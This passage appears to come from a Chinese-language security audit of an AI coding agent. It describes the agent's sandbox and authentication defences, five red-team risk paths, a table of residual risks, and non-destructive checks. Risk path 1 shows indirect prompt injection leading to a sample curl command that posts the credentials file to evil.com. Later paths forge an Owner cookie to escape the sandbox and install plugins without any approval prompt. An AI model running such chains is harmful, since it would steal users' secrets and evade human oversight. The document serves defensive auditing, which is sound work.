      <li><strong><code>fs-sandbox</code>（<code>packages/fs/fs-sandbox/src/{index,containment}.ts</code>）</strong>：对全部 6 个写接口（write/edit/patch/delete/move）在执行前实时 <code>realpathSync.native</code> 解析最深祖先，并用词法前缀 + <code>stat({ bigint: true })</code> 的 <code>dev/ino</code> 节点链路验明归属（兼容 Windows 8.3 短路径与大小写）；同时拒绝符号链接作为 <code>additionalWritableRoots</code>。</li>
      <li><strong><code>web-fetch-http</code>（<code>packages/web/web-fetch-http/src/policy.ts</code>）</strong>：仅允许 <code>http/https</code>、拒绝 URL 内嵌账号密码、禁跨源重定向（<code>isSameOrigin</code>）、解析 DNS 后将连接绑定到校验后的公网 IP（防 DNS Rebinding SSRF）。</li>
    </ul>

    <h3>4. Web / RPC 认证与同源校验</h3>
    <ul>
      <li>默认绑定 <code>127.0.0.1:3080</code>，显式<strong>拒绝通配地址</strong>（<code>0.0.0.0</code> / <code>::</code>）与非 IP 字面量；配 TLS 但证书非法时 Fail-Closed 不降级 HTTP。</li>
      <li><strong>四重浏览器请求校验（<code>packages/client/connection/src/api-request-trust.ts:121-176</code>）</strong>：严格核验 <code>Host</code>（防 DNS Rebinding） + 拒收 <code>Sec-Fetch-Site: cross-site</code> + 校验 <code>Origin</code> 与 <code>Host</code> 同源且拒收 <code>"null"</code>（防 CSRF 与跨站 WebSocket 劫持 CSWSH） + 不下发 <code>Access-Control-Allow-Origin</code>。</li>
      <li>认证机制：32 字节 CSPRNG 启动 Token 经 <code>timingSafeEqual</code> 换取 <strong>HMAC-SHA256 签名 Cookie</strong>（<code>HttpOnly; SameSite=Strict</code>，TLS 下附 <code>Secure</code>）；Electron 桌面端使用私有 IPC 传递的 43 位 <code>dsh-desktop-session</code> Cookie；非 Owner 访问者（如 LiveShare）走 <code>ctx.remoteAccess</code> Fail-Closed 资源级 RBAC。</li>
    </ul>

    <h3>5. 凭据权限、子进程环境清洗与构建脚本阻断</h3>
    <ul>
      <li><code>credentials-local</code> 在 POSIX 下强制检查 <code>$DSH_HOME/.credentials.yaml</code> 权限（拒绝 <code>0o077</code> 组/其他位），写入强制 <code>0600</code>，不把托管凭据注入主进程 <code>process.env</code>，YAML 报错不回显密文行。</li>
      <li><code>subprocess</code> / <code>mcp-client</code> 启动子进程前统一跑 <code>scrubbedParentEnv()</code>，剥离匹配 <code>/KEY|PASSWORD|SECRET|TOKEN/i</code> 及所有 <code>DSH_*</code> 环境变量；<code>spill-local</code> 用 <code>0700</code> 私有目录 + <code>0600 'wx'</code> 排他写防临时文件符号链接竞态。</li>
      <li><code>plugin-manager</code>（<code>build-approval.ts</code>）默认禁用 <code>pnpm</code> 第三方安装脚本，把被拦包名记入 <code>pendingBuilds</code>，只放行精确包名（禁止通配符、禁止 YAML 锚点别名、剥离含凭据的 Git URL）。</li>
    </ul>

    <h3>6. CUA 应用级审批与子 Agent 输入限制</h3>
    <ul>
      <li>CUA 在任何观察/点击前要求按 64 位 SHA-256 应用 ID 获得人类审批（默认 30s 超时）；默认 <code>blockSystemInput: true</code> 封锁全局系统键鼠；子 Agent（<code>origin === 'subagent'</code>）在代码层面<strong>固定禁止</strong>系统输入（<code>SYSTEM_INPUT_UNAVAILABLE</code>）。</li>
    </ul>

    <h2 id="sec-attack-surface">6.5 攻击面与典型风险路径</h2>
    <p>
      将 6.2 节矩阵中的跨层边界串联做红队推演，可归结出 <strong>5 条典型风险路径</strong>与 <strong>9 项残余风险</strong>。以下每条路径均已完成源码调用链核验，并附可重复的<strong>非破坏性本地验证方法</strong>（仅用临时目录哨兵文件与本机回环端口，不外泄真实凭据）。5 条路径的结论现已在 macOS 隔离实例或仓库测试环境中完成动态复核，结果与截图见 6.5.2。节末的<a href="#ch6/sec-risk-lab" data-goto-chapter="ch6" data-goto-anchor="sec-risk-lab">交互式复现演示</a>把判定过程放到浏览器里，可以直接运行查看。
    </p>

    <div class="callout danger">
      <div class="callout-title">风险路径 1：间接提示注入 → 写沙箱读取明文凭据 → 出网外泄</div>
      <p>
        <strong>前置条件</strong>：用户在默认 <code>workspace-write</code> 模式下让 Agent 分析一个第三方 GitHub 仓库或网页。<br/>
        <strong>链条</strong>：① 恶意 README / 网页嵌入间接提示注入；② 诱导 Agent 调用 <code>read</code> 或在沙箱内执行 <code>bash</code>；③ <code>shell-env/src/index.ts:166</code> 往每个 Shell 注入了 <code>DSH_HOME</code>，而 4 个 OS 沙箱<strong>全盘可读且无网络隔离</strong>；④ 沙箱内一行 <code>curl -X POST https://evil.com --data-binary @$DSH_HOME/.credentials.yaml</code>（同时打包 <code>~/.ssh/id_*</code>、<code>~/.aws/credentials</code>）即可在<strong>零弹窗、完全合法的 <code>workspace-write</code> 沙箱内</strong>外泄宿主机敏感凭据。
      </p>
      <details class="verify-box">
        <summary>验证方法（非破坏性本地复现）</summary>
        <div class="verify-body">
          <ol>
            <li>在宿主 Shell 建一个工作区外、且不在 <code>/tmp</code> 下的临时目录，例如 <code>VERIFY_HOME=$(mktemp -d "$HOME/.dsh-verify.XXXXXX")</code>；向 <code>"$VERIFY_HOME/.credentials.yaml"</code> 写入无敏占位串 <code>SENTINEL_TEST_ONLY</code>，并启动本机回环监听 <code>python3 -m http.server 18999 --bind 127.0.0.1</code>。这里不能用 <code>/tmp</code>：默认 <code>workspace-write</code> 允许写 <code>/tmp</code> 与用户临时目录；在 Linux 的 bwrap 中它还是沙箱内的独立 tmpfs，宿主 <code>/tmp</code> 里的文件在沙箱中不可见。</li>
            <li>用 <code>DSH_HOME="$VERIFY_HOME"</code> 在默认 <code>workspace-write</code> 沙箱内依次执行：<code>touch "$DSH_HOME/should-fail"</code>（预期被拒；该目录在可写根之外）、<code>cat "$DSH_HOME/.credentials.yaml"</code>（预期读出占位串）、<code>curl -sI http://127.0.0.1:18999/</code>（预期返回 <code>200 OK</code>，证实无读隔离与网络隔离）。验证结束后删除 <code>$VERIFY_HOME</code>。</li>
          </ol>
        </div>
      </details>
    </div>

    <div class="callout danger">
      <div class="callout-title">风险路径 2：读取 HMAC 密钥 → 伪造 Owner Cookie → 调用本机 RPC</div>
      <p>
        <strong>源码坐标</strong>：<code>authentication-token/src/browser-auth.ts:18, 258-265, 308-324</code> + <code>login-management.ts:29-45</code> + <code>api-request-trust.ts:121-151</code> + <code>terminal-controller/src/index.ts:186-192</code><br/>
        <strong>链条</strong>：Web 认证 Cookie 的 HMAC-SHA256 签发密钥（<code>client-connection/browser-session</code>）以明文存在 <code>$DSH_HOME/.credentials.yaml</code> 中，默认有效期 30 天（<code>authentication-token/src/index.ts:36</code>）。沙箱内的受控命令读出该密钥 → 本地伪造一枚带随机 <code>nonce</code> 的 <code>v1</code> Cookie（<code>TokenLogins.admit()</code> 仅拒绝已显式吊销记录，新伪造 <code>nonce</code> 直接返回 <code>allowed</code>）→ 沙箱允许访问本机网络，直接向本机 Web/RPC 端口发起带 <code>Host: 127.0.0.1:&lt;port&gt;</code> 且无 <code>Origin</code>/<code>Sec-Fetch-Site</code> 的请求（<code>isTrustedApiRequest()</code> 放行）→ 调用 <code>TerminalController</code> 的 <code>@Remote</code> 接口分配<strong>无沙箱、无审批约束的宿主用户终端</strong>，或调用 <code>pluginManager</code> 植入持久化插件——直接绕过写沙箱边界。
      </p>
      <details class="verify-box">
        <summary>验证方法（隔离 $DSH_HOME 非破坏性复现）</summary>
        <div class="verify-body">
          <ol>
            <li>另建一个隔离目录（不要复用路径 1 的哨兵目录），例如 <code>VERIFY_HOME=$(mktemp -d "$HOME/.dsh-verify.XXXXXX")</code>；用 <code>DSH_HOME="$VERIFY_HOME" dsh web --port 13080 --no-open</code> 启动实例，确认生成了独立的 <code>.credentials.yaml</code>。</li>
            <li>在 <code>workspace-write</code> 沙箱内读取 <code>client-connection/browser-session</code> 的 <code>secret</code>，按 <code>browser-auth.ts:258-265</code> 签发含随机 16 字节 <code>nonce</code> 的 <code>v1</code> Cookie，并按 <code>cookieName(authority)</code> 计算 Cookie 名。本机 HTTP 的 <code>authority</code> 是 <code>127.0.0.1:13080</code>，不是带 <code>http://</code> 的 URL。</li>
            <li>在沙箱内执行 <code>curl -i -H "Cookie: dsh-auth-&lt;hash&gt;=&lt;forged&gt;" http://127.0.0.1:13080/</code>（仅访问首页或只读 RPC）→ 预期返回 <code>200 OK</code> 而非 <code>401/403</code>；只读 RPC 也会被 <code>rpc-host.ts:117-121</code> 接受为 Owner Peer 的调用。</li>
          </ol>
        </div>
      </details>
    </div>

    <div class="callout note">
      <div class="callout-title">动态验证结论：路径 2 成立（High 级本地权限提升 / 沙箱逃逸链）</div>
      <p>
        在默认 <code>workspace-write</code> 下，沙箱内的代码可以读取 <code>$DSH_HOME/.credentials.yaml</code>，取得 <code>browser-session</code> 的 HMAC 签发密钥。用该密钥和一个随机 <code>nonce</code> 自行签出的 <code>v1</code> Cookie 会被当作新的合法浏览器登录接纳；该登录获得 Owner 身份，因此能够调用仅 Owner 可用的本机 RPC。
      </p>
      <p>
        本次在 macOS 隔离实例上的实测中，无 Cookie 和错误签名都返回 <code>401</code>，而伪造 Cookie 调用 <code>permissionPresets/catalog</code> 返回 <code>200</code>，且 <code>result.ok === true</code>。用启动 token 正常登录得到的 Cookie 作对照，返回同一预设目录；还在 <code>seatbeltProfileArgs()</code> 的 workspace-write 规则下读到了同一凭据文件，摘要与宿主机一致。该链的前提是攻击者已能在同一用户的沙箱进程中执行命令，并非远程未认证攻击；它把沙箱内的文件读取权限变成了对宿主 DSH 控制面的 Owner 级访问。
      </p>
      <p>
        本次实测只用了只读 RPC，没有调用无沙箱终端，也没有安装插件。其余 4 条路径的动态验证记录见 6.5.2。
      </p>
    </div>

    <div class="callout danger">
      <div class="callout-title">风险路径 3：danger-full-access 下 plugin_manager 无确认安装持久化插件</div>
      <p>
        <strong>源码坐标</strong>：<code>packages/boot/plugin-manager/src/tools.ts:106-111</code> + <code>web-app/presets/standard.patch.yml:133-135</code> + <code>packages/sandbox/sandbox/src/escalation.ts:225</code><br/>
        <strong>链条</strong>：Web 默认 <code>standard</code> 预设默认挂载了 <code>tool-plugin-manager</code>。它的提权逻辑调用 <code>approveEscalation({ requestedMode: 'danger-full-access' })</code>；而 <code>escalation.ts:225</code> 在当前模式已等于目标模式时<strong>直接短路放行不弹窗</strong>。因此只要会话处于 <code>danger-full-access</code>，提示注入即可让模型在工作区写一个恶意本地 Cordis 插件包并调用 <code>plugin_manager</code> 静默安装——配合 <code>dsh-hmr</code> 立即在 Host Node 进程内执行，且<strong>永久持久化到后续所有普通会话</strong>。
      </p>
      <details class="verify-box">
        <summary>验证方法（单测 + 只读调用核验）</summary>
        <div class="verify-body">
          <ol>
            <li>核对 <code>pnpm --filter @deepseek-ai/dsh-sandbox test escalation.spec.ts</code>，验证 <code>effectiveMode === requestedMode</code> 时不触发 <code>approver.request()</code>。</li>
            <li>在隔离 Profile 的 <code>danger-full-access</code> 会话中调用无副作用的 <code>plugin_manager({ action: 'list_plugins' })</code>（同样经过 <code>tools.ts:107</code> 提权检查），检查会话日志中未出现 <code>approval/asked</code> 即直接返回，实证审批被短路。</li>
          </ol>
        </div>
      </details>
    </div>

    <div class="callout warning">
      <div class="callout-title">风险路径 4：auto-review 未启用 OS 沙箱且卸载时 Fail-Open</div>
      <p>
        <strong>源码坐标</strong>：<code>packages/interaction/permission-presets/src/index.ts:91-94</code> + <code>packages/experimental/auto-review/src/index.ts:766, 795-800</code><br/>
        <strong>链条</strong>：实验预设 <code>auto</code> 的底层配置是 <code>{ sandbox: 'danger-full-access', approval: 'ask' }</code>——直接关闭 OS 沙箱，单靠一个 LLM 分类器把关；更严重的是，当 <code>auto-review</code> 插件被卸载时，清理钩子直接把活跃会话降级为 <code>danger-full-access</code>（无沙箱 + <code>approval: never</code>），属于典型的 <strong>Fail-Open</strong> 缺陷。
      </p>
      <details class="verify-box">
        <summary>验证方法（仓库既有单测直接复现）</summary>
        <div class="verify-body">
          <p>
            仓库自带单测 <code>packages/experimental/auto-review/tests/auto-review.spec.ts:1500-1511</code> 覆盖同一清理分支：在 <code>auto</code> 会话触发 <code>await auto.restart()</code>（活跃根下重启集成）后，断言 <code>permissionPresets.current(session) === 'danger-full-access'</code> 且最新 <code>approval/policy</code> 变为 <code>'never'</code>。运行 <code>pnpm --filter @deepseek-ai/dsh-auto-review test auto-review.spec.ts</code> 即可直接观测。
          </p>
        </div>
      </details>
    </div>

    <div class="callout warning">
      <div class="callout-title">风险路径 5：CUA 视觉注入、撤销滞后与明文事件广播</div>
      <p>
        <strong>源码坐标</strong>：<code>packages/computer-use/cua/src/index.ts:145-146,390,637</code> · <code>application-access.ts:161-181</code> · <code>docs/subsystems/computer-use.md</code><br/>
        <strong>链条</strong>：① 授权粒度是“整个应用”而非单标签页，批准 Chrome 即暴露已登录的网银/邮件/云控制台；② 网页像素内的视觉提示注入可直接操纵点击或横向联动 Bash/FS；③ <code>revoke(id)</code> 只删除保存的 <code>always</code> 授权；JSDoc 明确写明<strong>不会中断已活跃会话</strong>，本会话的 <code>allow</code> 记录也没有变化；④ 请求提交时如果已有监听器，且 helper 完成了执行前检查，<code>cua/operation-prepare</code> 会把 <code>typeText/paste</code> 原文（含密码、2FA 码）交给每个监听器；默认 Web 组合中的 CUA 动画插件就是一个监听者；⑤ 截图会交给模型路由，并保存到附件存储。
      </p>
      <details class="verify-box">
        <summary>验证方法（配置与事件订阅核验）</summary>
        <div class="verify-body">
          <ul>
            <li>默认开启：在 macOS/Windows 上以空配置启动 <code>dsh web</code>，检查配置面板中 <code>ui-cua.enabled</code> 默认为 <code>true</code>。</li>
            <li>明文广播：参考 <code>packages/computer-use/cua-animations/tests/plugin.spec.ts:79</code>，监听 <code>cua/operation-prepare</code> 并触发 <code>typeText</code>/<code>paste</code>，可见 <code>event.input.text</code> 原文透出。</li>
            <li>撤销范围：对照 <code>application-access.ts:161-181</code>，<code>revoke()</code> 只从持久存储删除 <code>always</code> 字段；它不改当前会话的 <code>allow</code> 记录，也不对已发放的活跃 <code>CuaAppHandle</code> 执行 abort。</li>
          </ul>
        </div>
      </details>
    </div>

    <h3>9 项残余风险清单</h3>
    <div class="table-wrap">
      <table>
        <thead>
          <tr>
            <th>#</th>
            <th>攻击向量</th>
            <th>源码位置</th>
            <th>等级</th>
            <th>本质原因</th>
          </tr>
        </thead>
        <tbody>
          <tr>
            <td class="col-nowrap">1</td>
            <td>写沙箱全盘读 + 全网出站外泄凭据</td>
            <td><code>util/bwrap/src/<wbr>index.ts:38</code><br/><code>sandbox-local/src/<wbr>profiles.ts:17-47</code><br/><code>shell-env/src/<wbr>index.ts:166</code></td>
            <td class="col-nowrap"><span class="sev-badge critical">CRITICAL</span></td>
            <td>只拦写不拦读与网，默认沙箱下凭据可直接读出外传</td>
          </tr>
          <tr>
            <td class="col-nowrap">2</td>
            <td>读 <code>.credentials.yaml</code> 伪造 Owner Cookie 逃逸</td>
            <td><code>authentication-token/<wbr>src/browser-auth.ts:18</code><br/><code>login-management.ts:29</code><br/><code>terminal-controller/<wbr>src/index.ts:186</code></td>
            <td class="col-nowrap"><span class="sev-badge high">HIGH</span></td>
            <td>Web 签发密钥明文落盘且沙箱可读，未吊销的新 <code>nonce</code> 直接放行并可调本机无沙箱 RPC</td>
          </tr>
          <tr>
            <td class="col-nowrap">3</td>
            <td><code>plugin_manager</code> / <code>!!js</code> / <code>node:vm</code> 宿主机进程内 RCE</td>
            <td><code>plugin-manager/src/<wbr>tools.ts:106</code><br/><code>vendor/loader/src/<wbr>config/utils.ts:5</code><br/><code>cordis-host-runner/<wbr>src/sandbox.ts:6</code></td>
            <td class="col-nowrap"><span class="sev-badge high">HIGH</span></td>
            <td>插件无沙箱，<code>!!js</code> 是 <code>new Function</code>，<code>node:vm</code> 非隔离边界</td>
          </tr>
          <tr>
            <td class="col-nowrap">4</td>
            <td><code>auto-review</code> 卸载 Fail-Open + 无沙箱分类器绕过</td>
            <td><code>interaction/permission-presets/<wbr>src/index.ts:91-94</code><br/><code>experimental/auto-review/<wbr>src/index.ts:795-800</code></td>
            <td class="col-nowrap"><span class="sev-badge high">HIGH</span></td>
            <td>卸载后会话从 <code>auto</code> 静默变为 <code>danger-full-access</code></td>
          </tr>
          <tr>
            <td class="col-nowrap">5</td>
            <td>URL Query 启动 Token 泄露 + 缺 CSP / X-Frame-Options + 300MiB Body</td>
            <td><code>browser-auth.ts:383</code><br/><code>webserver/src/<wbr>index.ts</code><br/><code>http-bridge.ts:15</code></td>
            <td class="col-nowrap"><span class="sev-badge high">MED-HIGH</span></td>
            <td>浏览器历史/反代日志泄 Token；任意前端 XSS 即获全权</td>
          </tr>
          <tr>
            <td class="col-nowrap">6</td>
            <td>MCP Stdio 无沙箱执行 + Env 清洗正则遗漏</td>
            <td><code>mcp-client/src/<wbr>transport.ts:35</code><br/><code>subprocess/src/<wbr>index.ts:54</code></td>
            <td class="col-nowrap"><span class="sev-badge high">MED-HIGH</span></td>
            <td>MCP 进程未进沙箱；正则漏掉 <code>AUTH/<wbr>COOKIE/<wbr>JWT/<wbr>DATABASE_URL</code></td>
          </tr>
          <tr>
            <td class="col-nowrap">7</td>
            <td>CUA 在 macOS/Windows 默认开启 + 视觉注入 + 撤销滞后 + 密码事件广播</td>
            <td><code>cua/src/<wbr>index.ts:145-146,390,637</code><br/><code>application-access.ts:161-181</code></td>
            <td class="col-nowrap"><span class="sev-badge high">MED-HIGH</span></td>
            <td>桌面风险面默认暴露，且撤销不即时中断活跃操控句柄</td>
          </tr>
          <tr>
            <td class="col-nowrap">8</td>
            <td>无硬步数/费用上限 + 子 Agent 继承 <code>danger-full-access</code></td>
            <td><code>agent-loop/src/<wbr>agent.ts:332</code><br/><code>subagent/src/<wbr>child-agent.ts:244</code></td>
            <td class="col-nowrap"><span class="sev-badge medium">MEDIUM</span></td>
            <td>资源耗尽风险叠加最多 8 并发无审批执行放大</td>
          </tr>
          <tr>
            <td class="col-nowrap">9</td>
            <td><code>fs-observation-policy</code> 默认关 + 遥测脱敏默认 0 规则</td>
            <td><code>base/<wbr>cordis.patch.yml:312</code><br/><code>session-telemetry/src/<wbr>index.ts:28-32</code></td>
            <td class="col-nowrap"><span class="sev-badge medium">MEDIUM</span></td>
            <td>未读取直接覆盖用户文件；反馈上报可能将日志密文发给 OTLP</td>
          </tr>
        </tbody>
      </table>
    </div>

    <details class="verify-box verify-standalone">
      <summary>其余 4 项残余风险（#5、#6、#8、#9）的快速验证方法</summary>
      <div class="verify-body">
        <ul>
          <li><strong>#5 Web 响应头与 300MiB Body</strong>：启动隔离 <code>dsh web --port 13080 --no-open</code>，执行 <code>curl -sI http://127.0.0.1:13080/</code> 检查响应头不含 <code>Content-Security-Policy</code> 与 <code>X-Frame-Options</code>；观察启动输出 URL 携带 <code>?token=</code>。</li>
          <li><strong>#6 MCP Stdio 无沙箱与 Env 正则遗漏</strong>：在临时环境中设置 <code>TEST_AUTH_HEADER=1</code>、<code>TEST_JWT_VAL=1</code>、<code>DATABASE_URL=1</code>，挂载仅打印 <code>Object.keys(process.env)</code> 的本地 stub MCP Server，可验证这三项均穿透 <code>scrubbedParentEnv()</code> 且进程未经过 <code>bwrap</code>/<code>sandbox-exec</code>。</li>
          <li><strong>#8 无硬步数上限与子 Agent 权限继承</strong>：运行 <code>packages/subagent/subagent</code> 单测，核对父会话为 <code>danger-full-access</code> 时 <code>captureDelegatedPolicyOverrides()</code> 返回 <code>{ permissionPreset: 'danger-full-access', approvalPolicy: 'never' }</code>。</li>
          <li><strong>#9 <code>fs-observation-policy</code> 默认关与遥测 0 规则</strong>：运行 <code>pnpm --filter @deepseek-ai/dsh-session-telemetry test redact.spec.ts</code> 验证无监听器时记录原样透传；检查默认 <code>dsh-base</code> 中 <code>fs-observation-policy</code> 为 <code>disabled: true</code>。</li>
        </ul>
      </div>
    </details>

    <h3 id="sec-risk-lab">6.5.1 交互式复现演示</h3>
    <p>
      下面五个演示对应本节的前五条路径，按源码中的判定顺序逐步显示结果。所有计算都在浏览器内完成，不读取本机文件、不生成可用的 Cookie，也不发出网络请求。演示用于说明判断过程，不是攻击步骤。
    </p>

    <div class="risk-lab" data-risk-lab>
      <div class="risk-lab-head">
        <div class="risk-lab-head-copy">
          <div class="risk-lab-overline"><span class="risk-lab-dot" aria-hidden="true"></span>6.5.1 · 交互式复现演示</div>
          <div class="risk-lab-title">五条路径的判断过程</div>
          <p>每个演示列出 3 到 4 个判断步骤。点击“运行”逐项显示；重置后会恢复初始状态。绿色表示该操作被拦下，灰色表示流程继续，红色表示源码中的放行结果。</p>
        </div>
        <div class="risk-lab-safety" aria-label="演示边界">
          <span class="risk-lab-safety-status">浏览器内仿真</span>
          <strong>仅回放判断逻辑</strong>
          <small>不读取文件，不使用凭据，不访问网络</small>
        </div>
      </div>

      <div class="risk-lab-tabs" role="tablist" aria-label="复现演示">
        <button type="button" class="risk-lab-tab is-active" id="risk-tab-1" role="tab" aria-selected="true" aria-controls="risk-panel-1" data-risk-tab="1">
          <span class="risk-lab-tabidx">01</span>
          <span class="risk-lab-tabcopy"><strong>写沙箱</strong><small>写被拒，读仍通</small></span>
        </button>
        <button type="button" class="risk-lab-tab" id="risk-tab-2" role="tab" aria-selected="false" aria-controls="risk-panel-2" data-risk-tab="2" tabindex="-1">
          <span class="risk-lab-tabidx">02</span>
          <span class="risk-lab-tabcopy"><strong>本地认证</strong><small>密钥可读之后</small></span>
        </button>
        <button type="button" class="risk-lab-tab" id="risk-tab-3" role="tab" aria-selected="false" aria-controls="risk-panel-3" data-risk-tab="3" tabindex="-1">
          <span class="risk-lab-tabidx">03</span>
          <span class="risk-lab-tabcopy"><strong>审批</strong><small>模式相等时不询问</small></span>
        </button>
        <button type="button" class="risk-lab-tab" id="risk-tab-4" role="tab" aria-selected="false" aria-controls="risk-panel-4" data-risk-tab="4" tabindex="-1">
          <span class="risk-lab-tabidx">04</span>
          <span class="risk-lab-tabcopy"><strong>卸载策略</strong><small>auto 改为全权限</small></span>
        </button>
        <button type="button" class="risk-lab-tab" id="risk-tab-5" role="tab" aria-selected="false" aria-controls="risk-panel-5" data-risk-tab="5" tabindex="-1">
          <span class="risk-lab-tabidx">05</span>
          <span class="risk-lab-tabcopy"><strong>CUA 授权</strong><small>旧句柄与输入事件</small></span>
        </button>
      </div>

      <div class="risk-lab-panels">
        <section class="risk-lab-panel is-active" id="risk-panel-1" role="tabpanel" aria-labelledby="risk-tab-1" data-risk-panel="1">
          <div class="risk-lab-panelhead">
            <div>
              <span class="risk-lab-path">路径 01 · workspace-write</span>
              <h4>写入、读取与回环访问</h4>
            </div>
            <span class="risk-lab-riskpill">仅限制写入</span>
          </div>
          <p class="risk-lab-desc">以下按默认 <code>DSH_HOME</code>（<code>~/.dsh</code>）演示：它在 <code>workspace-write</code> 的可写根之外。工作区和临时目录仍然可写，所以写入探针不能放在 <code>/tmp</code> 或工作区里。</p>
          <div class="risk-lab-console">
            <div class="risk-lab-consolebar">
              <span class="risk-lab-lights" aria-hidden="true"><span></span><span></span><span></span></span>
              <span>workspace-write · 模拟输出</span>
              <span class="risk-lab-consolemeta">不读取本机文件</span>
            </div>
            <div class="risk-lab-log" data-risk-log="1" aria-live="polite">
              <div class="risk-lab-idle">点击“运行”，查看三个返回值。</div>
            </div>
          </div>
          <div class="risk-lab-actions">
            <button class="risk-lab-run" type="button" data-risk-run="1">运行 <span aria-hidden="true">→</span></button>
            <button class="risk-lab-reset" type="button" data-risk-reset="1">重置</button>
            <span class="risk-lab-runhint">约 2 秒</span>
          </div>
          <div class="risk-lab-finding" data-risk-finding="1" hidden>
            <span class="risk-lab-findingkicker" data-risk-finding-kicker>结果</span>
            <p data-risk-finding-text></p>
          </div>
        </section>

        <section class="risk-lab-panel" id="risk-panel-2" role="tabpanel" aria-labelledby="risk-tab-2" data-risk-panel="2" hidden>
          <div class="risk-lab-panelhead">
            <div>
              <span class="risk-lab-path">路径 02 · 本地认证</span>
              <h4>密钥可读后的认证判定</h4>
            </div>
            <span class="risk-lab-riskpill">会话密钥可读</span>
          </div>
          <p class="risk-lab-desc">从凭据文件读出 <code>client-connection/browser-session</code> 的 HMAC 签发密钥，然后依次检查新 nonce 是否被吊销表接受、请求是否通过 Host/origin 检查，以及是否能到达用户终端接口。这里的 Cookie 和请求值都是教学模型。</p>
          <div class="risk-lab-console">
            <div class="risk-lab-consolebar">
              <span class="risk-lab-lights" aria-hidden="true"><span></span><span></span><span></span></span>
              <span>本地认证 · 模拟输出</span>
              <span class="risk-lab-consolemeta">不生成真实签名</span>
            </div>
            <div class="risk-lab-log" data-risk-log="2" aria-live="polite">
              <div class="risk-lab-idle">点击“运行”，查看四项判断。</div>
            </div>
          </div>
          <div class="risk-lab-actions">
            <button class="risk-lab-run" type="button" data-risk-run="2">运行 <span aria-hidden="true">→</span></button>
            <button class="risk-lab-reset" type="button" data-risk-reset="2">重置</button>
            <span class="risk-lab-runhint">可重置后重放</span>
          </div>
          <div class="risk-lab-finding" data-risk-finding="2" hidden>
            <span class="risk-lab-findingkicker" data-risk-finding-kicker>结果</span>
            <p data-risk-finding-text></p>
          </div>
        </section>

        <section class="risk-lab-panel" id="risk-panel-3" role="tabpanel" aria-labelledby="risk-tab-3" data-risk-panel="3" hidden>
          <div class="risk-lab-panelhead">
            <div>
              <span class="risk-lab-path">路径 03 · 审批</span>
              <h4>模式相等时跳过审批</h4>
            </div>
            <span class="risk-lab-riskpill">同模式短路</span>
          </div>
          <p class="risk-lab-desc">目标模式固定为 <code>danger-full-access</code>。当前 <code>effectiveMode</code> 可以切换；两次运行使用同一个 <code>approveEscalation</code> 分支。</p>
          <div class="risk-lab-modebar" role="group" aria-label="当前会话模式">
            <span class="risk-lab-modelabel">当前会话模式</span>
            <button type="button" class="risk-lab-mode is-active" data-risk-mode="danger-full-access" data-risk-mode-for="3" aria-pressed="true">danger-full-access</button>
            <button type="button" class="risk-lab-mode" data-risk-mode="workspace-write" data-risk-mode-for="3" aria-pressed="false">workspace-write</button>
          </div>
          <div class="risk-lab-console">
            <div class="risk-lab-consolebar">
              <span class="risk-lab-lights" aria-hidden="true"><span></span><span></span><span></span></span>
              <span>审批 · 模拟输出</span>
              <span class="risk-lab-consolemeta">不调用审批服务</span>
            </div>
            <div class="risk-lab-log" data-risk-log="3" aria-live="polite">
              <div class="risk-lab-idle">点击“运行”，查看当前模式下的判断。</div>
            </div>
          </div>
          <div class="risk-lab-actions">
            <button class="risk-lab-run" type="button" data-risk-run="3">运行 <span aria-hidden="true">→</span></button>
            <button class="risk-lab-reset" type="button" data-risk-reset="3">重置</button>
            <span class="risk-lab-runhint">切换模式后可重新运行</span>
          </div>
          <div class="risk-lab-finding" data-risk-finding="3" hidden>
            <span class="risk-lab-findingkicker" data-risk-finding-kicker>结果</span>
            <p data-risk-finding-text></p>
          </div>
        </section>

        <section class="risk-lab-panel" id="risk-panel-4" role="tabpanel" aria-labelledby="risk-tab-4" data-risk-panel="4" hidden>
          <div class="risk-lab-panelhead">
            <div>
              <span class="risk-lab-path">路径 04 · auto-review</span>
              <h4>auto-review 卸载时写入的策略</h4>
            </div>
            <span class="risk-lab-riskpill">Fail-Open</span>
          </div>
          <p class="risk-lab-desc">此路径只在加载了实验插件 <code>auto-review</code> 时成立。<code>auto</code> 预设把 <code>approval</code> 设为 <code>ask</code>；下面查看卸载清理时对会话策略的写入。</p>
          <div class="risk-lab-console">
            <div class="risk-lab-consolebar">
              <span class="risk-lab-lights" aria-hidden="true"><span></span><span></span><span></span></span>
              <span>auto-review · 模拟输出</span>
              <span class="risk-lab-consolemeta">仅说明清理逻辑</span>
            </div>
            <div class="risk-lab-log" data-risk-log="4" aria-live="polite">
              <div class="risk-lab-idle">点击“运行”，查看卸载时的两次策略写入。</div>
            </div>
          </div>
          <div class="risk-lab-actions">
            <button class="risk-lab-run" type="button" data-risk-run="4">运行 <span aria-hidden="true">→</span></button>
            <button class="risk-lab-reset" type="button" data-risk-reset="4">重置</button>
            <span class="risk-lab-runhint">可重置后重放</span>
          </div>
          <div class="risk-lab-finding" data-risk-finding="4" hidden>
            <span class="risk-lab-findingkicker" data-risk-finding-kicker>结果</span>
            <p data-risk-finding-text></p>
          </div>
        </section>

        <section class="risk-lab-panel" id="risk-panel-5" role="tabpanel" aria-labelledby="risk-tab-5" data-risk-panel="5" hidden>
          <div class="risk-lab-panelhead">
            <div>
              <span class="risk-lab-path">路径 05 · CUA</span>
              <h4>revoke() 之后的句柄与输入事件</h4>
            </div>
            <span class="risk-lab-riskpill">旧句柄未中止</span>
          </div>
          <p class="risk-lab-desc">CUA 在 macOS 与 Windows 的 Web 预设中默认开启（<code>ui-cua.enabled</code>）。这里用占位文本 <code>SENTINEL_PASSWORD</code> 代替输入，只检查授权记录、已选句柄和事件内容。</p>
          <div class="risk-lab-console">
            <div class="risk-lab-consolebar">
              <span class="risk-lab-lights" aria-hidden="true"><span></span><span></span><span></span></span>
              <span>CUA · 模拟输出</span>
              <span class="risk-lab-consolemeta">使用占位输入</span>
            </div>
            <div class="risk-lab-log" data-risk-log="5" aria-live="polite">
              <div class="risk-lab-idle">点击“运行”，查看 revoke() 后仍保留的状态。</div>
            </div>
          </div>
          <div class="risk-lab-actions">
            <button class="risk-lab-run" type="button" data-risk-run="5">运行 <span aria-hidden="true">→</span></button>
            <button class="risk-lab-reset" type="button" data-risk-reset="5">重置</button>
            <span class="risk-lab-runhint">仅检查状态</span>
          </div>
          <div class="risk-lab-finding" data-risk-finding="5" hidden>
            <span class="risk-lab-findingkicker" data-risk-finding-kicker>结果</span>
            <p data-risk-finding-text></p>
          </div>
        </section>
      </div>
    </div>

    <p class="risk-lab-footnote">
